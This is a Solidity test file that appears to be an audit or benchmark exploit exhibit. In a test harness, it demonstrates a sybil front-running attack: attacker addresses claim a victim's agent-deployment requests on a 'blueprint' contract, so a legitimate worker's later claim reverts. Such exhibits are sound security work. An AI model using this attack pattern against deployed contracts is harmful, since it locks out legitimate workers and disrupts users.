// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant LEGIT_WORKER = address(0x1234);
    address constant FEE_WALLET = address(0xFEE);

    function setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function createAgentRequest(address user, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));
    }

    function claimAs(address worker, bytes32 pid, bytes32 req) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function sybilAttack() private returns (bytes32 pidB, bytes32 reqB) {
        pidB = keccak256("projB");
        reqB = createAgentRequest(VICTIM, pidB, "proposalB", "urlB");
        address[3] memory attackers = [address(0xA1), address(0xA2), address(0xA3)];
        for (uint256 i = 0; i < 3; i++) {
            _attacker(attackers[i]);
            bytes32 pid = i == 0 ? pidB : keccak256(abi.encodePacked("projB", i));
            bytes32 req = i == 0 ? reqB : createAgentRequest(VICTIM, pid, "proposal", "url");
            claimAs(attackers[i], pid, req);
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        setupPayment();

        bytes32 pidA = keccak256("projA");
        bytes32 reqA = createAgentRequest(VICTIM, pidA, "proposalA", "urlA");
        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("claimDeployment", address(blueprint), abi.encodeWithSelector(sel, pidA, reqA));
        assertTrue(okBefore, "before probe failed");

        (bytes32 pidB, bytes32 reqB) = sybilAttack();

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("claimDeployment", address(blueprint), abi.encodeWithSelector(sel, pidB, reqB));
        assertFalse(okAfter, "after probe should revert");
    }
}
